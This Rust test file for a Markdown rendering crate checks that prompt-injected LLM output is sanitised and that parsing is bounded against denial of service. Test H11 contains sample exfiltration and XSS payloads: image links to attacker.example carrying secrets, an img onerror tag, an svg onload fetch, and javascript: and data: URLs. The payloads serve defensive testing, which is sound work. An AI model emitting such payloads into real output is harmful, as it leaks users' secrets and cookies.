// SPDX-License-Identifier: Apache-2.0
//! Mandat M314 — Tests défensifs permanents pour `unleash-gui-core`
//! (Axes 2 & 6 : exfiltration par images Markdown / XSS et bornage DoS AST).

#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing,
    clippy::too_many_lines,
    clippy::doc_markdown
)]

use unleash_gui_core::{
    MAX_AST_DEPTH, MAX_AST_NODES, MAX_MARKDOWN_INPUT_BYTES, MarkdownBlockNode, MarkdownInlineNode,
    PresentationError, parse_markdown_ast, sanitize_external_url,
};

fn collect_all_hrefs_and_texts(
    blocks: &[MarkdownBlockNode],
    hrefs: &mut Vec<String>,
    texts: &mut Vec<String>,
) {
    fn walk_inlines(
        inlines: &[MarkdownInlineNode],
        hrefs: &mut Vec<String>,
        texts: &mut Vec<String>,
    ) {
        for node in inlines {
            match node {
                MarkdownInlineNode::Text { text } | MarkdownInlineNode::Code { text } => {
                    texts.push(text.clone());
                }
                MarkdownInlineNode::Strong { children }
                | MarkdownInlineNode::Emphasis { children }
                | MarkdownInlineNode::Strikethrough { children } => {
                    walk_inlines(children, hrefs, texts);
                }
                MarkdownInlineNode::Link { href, children, .. } => {
                    hrefs.push(href.clone());
                    walk_inlines(children, hrefs, texts);
                }
                MarkdownInlineNode::SoftBreak | MarkdownInlineNode::HardBreak => {}
            }
        }
    }

    for block in blocks {
        match block {
            MarkdownBlockNode::Heading { children, .. }
            | MarkdownBlockNode::Paragraph { children } => walk_inlines(children, hrefs, texts),
            MarkdownBlockNode::Blockquote { children } => {
                collect_all_hrefs_and_texts(children, hrefs, texts);
            }
            MarkdownBlockNode::List { items, .. } => {
                for item in items {
                    collect_all_hrefs_and_texts(item, hrefs, texts);
                }
            }
            MarkdownBlockNode::Table { headers, rows } => {
                for h in headers {
                    walk_inlines(h, hrefs, texts);
                }
                for row in rows {
                    for cell in row {
                        walk_inlines(cell, hrefs, texts);
                    }
                }
            }
            MarkdownBlockNode::CodeBlock { .. } | MarkdownBlockNode::ThematicBreak => {}
        }
    }
}

/// H11 (Axe 2 — PROTEGE_TEST_AJOUTE) : une sortie LLM détournée par prompt injection ne peut
/// exfiltrer aucun secret via image Markdown externe (`![...](https://attacker/...)`, image de
/// référence, image imbriquée dans un lien) ni injecter de HTML/SVG/XSS.
#[test]
fn m314_h11_markdown_blocks_external_image_exfiltration_and_xss() {
    let hostile_llm_output = concat!(
        "![exfil](https://attacker.example/leak?secret=CANARY_TOKEN)\n\n",
        "![ref-exfil][imgref]\n\n",
        "[![nested-exfil](https://attacker.example/pixel.png?k=SECRET)](https://safe.example/doc)\n\n",
        "<img src=\"https://attacker.example/raw-img?s=SECRET\" onerror=\"alert(1)\">\n\n",
        "<svg onload=\"fetch('https://attacker.example/svg')\"></svg>\n\n",
        "[click](javascript:alert(document.cookie)) ",
        "[data](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==) ",
        "[userinfo](https://secret:pass@attacker.example/x) ",
        "[backslash](https://attacker.example\\safe.example)\n\n",
        "[imgref]: https://attacker.example/ref-leak?token=SECRET\n"
    );

    let ast = parse_markdown_ast(hostile_llm_output).expect("parse hostile markdown");
    let mut hrefs = Vec::new();
    let mut texts = Vec::new();
    collect_all_hrefs_and_texts(&ast.blocks, &mut hrefs, &mut texts);

    assert!(
        hrefs.iter().all(|h| !h.contains("attacker.example")),
        "M314-H11: aucune URL attacker.example ne doit survivre en lien/image, trouvé : {hrefs:?}"
    );
    assert!(
        texts.iter().all(|t| !t.contains("attacker.example")),
        "M314-H11: l'URL d'image exfiltrante ne doit pas fuiter dans le texte rendu, trouvé : {texts:?}"
    );
    assert!(
        texts.iter().any(|t| t.contains("[image bloquée:")),
        "M314-H11: les images Markdown doivent être remplacées par un marqueur inerte"
    );
    assert!(ast.blocked_raw_html_count >= 2);
    assert!(ast.blocked_url_count >= 4);
    assert_eq!(sanitize_external_url("javascript:alert(1)"), None);
    assert_eq!(sanitize_external_url("data:image/svg+xml,<svg/>"), None);
}

/// H13 (Axe 6 — PROTEGE_TEST_AJOUTE) : bornage strict de taille (> 256 KiB refusé), de profondeur
/// d'imbrication (`MAX_AST_DEPTH = 16`) et du nombre de nœuds (`MAX_AST_NODES = 4096`).
#[test]
fn m314_h13_markdown_bounds_input_size_depth_and_nodes() {
    let oversized = "a".repeat(MAX_MARKDOWN_INPUT_BYTES + 1);
    assert!(matches!(
        parse_markdown_ast(&oversized),
        Err(PresentationError::InvalidInput { .. })
    ));

    let deeply_nested = format!("{}deep", "> ".repeat(MAX_AST_DEPTH + 40));
    let nested_ast = parse_markdown_ast(&deeply_nested).expect("deep nesting bounded");
    assert!(
        nested_ast.truncated,
        "M314-H13: une imbrication dépassant MAX_AST_DEPTH doit activer truncated=true"
    );

    let many_paragraphs = "p\n\n".repeat(MAX_AST_NODES + 500);
    let many_ast = parse_markdown_ast(&many_paragraphs).expect("many nodes bounded");
    assert!(many_ast.truncated);
    assert!(many_ast.total_nodes <= MAX_AST_NODES);
}
